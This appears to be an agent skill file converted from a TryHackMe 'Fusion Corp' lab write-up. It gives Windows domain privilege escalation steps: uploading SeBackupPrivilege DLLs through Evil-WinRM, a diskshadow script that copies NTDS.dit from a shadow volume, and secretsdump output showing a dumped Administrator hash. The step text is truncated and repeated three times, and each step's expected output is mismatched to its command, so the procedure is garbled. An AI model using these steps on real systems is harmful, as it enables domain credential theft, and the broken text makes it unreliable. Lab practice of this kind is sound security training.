---
id: challenge-fusion-corp-6a9962
name: Fusion Corp
description: FUSION CORP =========== Start with nmap scan
category: web
triggers: [fusion corp, general, unknown, fusion, corp]
tools: [nmap, gobuster, file, hashcat, john, evil-winrm]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-80fa43b90376
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Fusion Corp

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-80fa43b90376.json` (`TECH-5772A81524E409D0`)
**Source validation:** `imported`

## When to use

- Fusion Corp
- general
- Unknown

## Steps

### 1. User 3 (Administrator)

jmurphy have backup privilege we can abuse this. need to download these dll on you PC 1st SeBackupPrivilegeUtils.dll, SeBackupPrivilegeCmdLets.dll 1. Create folder 2. create file name diskshadow.txt and add this 3. upload the downloaded dll files and diskshadow.txt file 4. run the diskshadow.txt file, you can download text file here. 5. Import the uploaded dll modules 6. Copy the SYSTEM file and NTDS.dit to c:\tmp and download it to your PC 7. Using Impacket-Secretdump.py get all hasher and logi

```bash
*Evil-WinRM* PS C:\> mkdir c:\tmp
```

**Expected:** └─$ secretsdump.py -system system -ntds ntds.dit LOCAL Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation [*] Target system bootKey: 0xeafd8ccae4277851fc8684b967747318 [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash) [*] Searching for pekList, be patient [*] PEK # 0 found and decrypted: 76cf6bbf02e743fac12666e5a41342a7 [*] Reading and decrypting hashes from ntds.dit Administrator:500:aad3b435b51404eeaad3b435b51404ee:9653b02d945329c7270525c4c2a69c6

### 2. User 3 (Administrator) (command 2)

jmurphy have backup privilege we can abuse this. need to download these dll on you PC 1st SeBackupPrivilegeUtils.dll, SeBackupPrivilegeCmdLets.dll 1. Create folder 2. create file name diskshadow.txt and add this 3. upload the downloaded dll files and diskshadow.txt file 4. run the diskshadow.txt file, you can download text file here. 5. Import the uploaded dll modules 6. Copy the SYSTEM file and NTDS.dit to c:\tmp and download it to your PC 7. Using Impacket-Secretdump.py get all hasher and logi Documented artifact: set context persistent nowriters # set metadata c:\tmp\metadata.cab # add volume c: alias myAlias # create # expose %myAlias% x: # exec "cmd.exe" /c copy x:\windows\ntds\ntds.dit c:\tmp\ntds.dit # delete shadows volume %myAlias% # reset #

**Expected:** └─$ secretsdump.py -system system -ntds ntds.dit LOCAL Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation [*] Target system bootKey: 0xeafd8ccae4277851fc8684b967747318 [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash) [*] Searching for pekList, be patient [*] PEK # 0 found and decrypted: 76cf6bbf02e743fac12666e5a41342a7 [*] Reading and decrypting hashes from ntds.dit Administrator:500:aad3b435b51404eeaad3b435b51404ee:9653b02d945329c7270525c4c2a69c6

### 3. User 3 (Administrator) (command 3)

jmurphy have backup privilege we can abuse this. need to download these dll on you PC 1st SeBackupPrivilegeUtils.dll, SeBackupPrivilegeCmdLets.dll 1. Create folder 2. create file name diskshadow.txt and add this 3. upload the downloaded dll files and diskshadow.txt file 4. run the diskshadow.txt file, you can download text file here. 5. Import the uploaded dll modules 6. Copy the SYSTEM file and NTDS.dit to c:\tmp and download it to your PC 7. Using Impacket-Secretdump.py get all hasher and logi

```bash
*Evil-WinRM* PS C:\tmp> upload SeBackupPrivilegeCmdLets.dll

*Evil-WinRM* PS C:\tmp> upload SeBackupPrivilegeUtils.dll

*Evil-WinRM* PS C:\tmp> upload diskshadow.txt
```

**Expected:** └─$ secretsdump.py -system system -ntds ntds.dit LOCAL Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation [*] Target system bootKey: 0xeafd8ccae4277851fc8684b967747318 [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash) [*] Searching for pekList, be patient [*] PEK # 0 found and decrypted: 76cf6bbf02e743fac12666e5a41342a7 [*] Reading and decrypting hashes from ntds.dit Administrator:500:aad3b435b51404eeaad3b435b51404ee:9653b02d945329c7270525c4c2a69c6

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
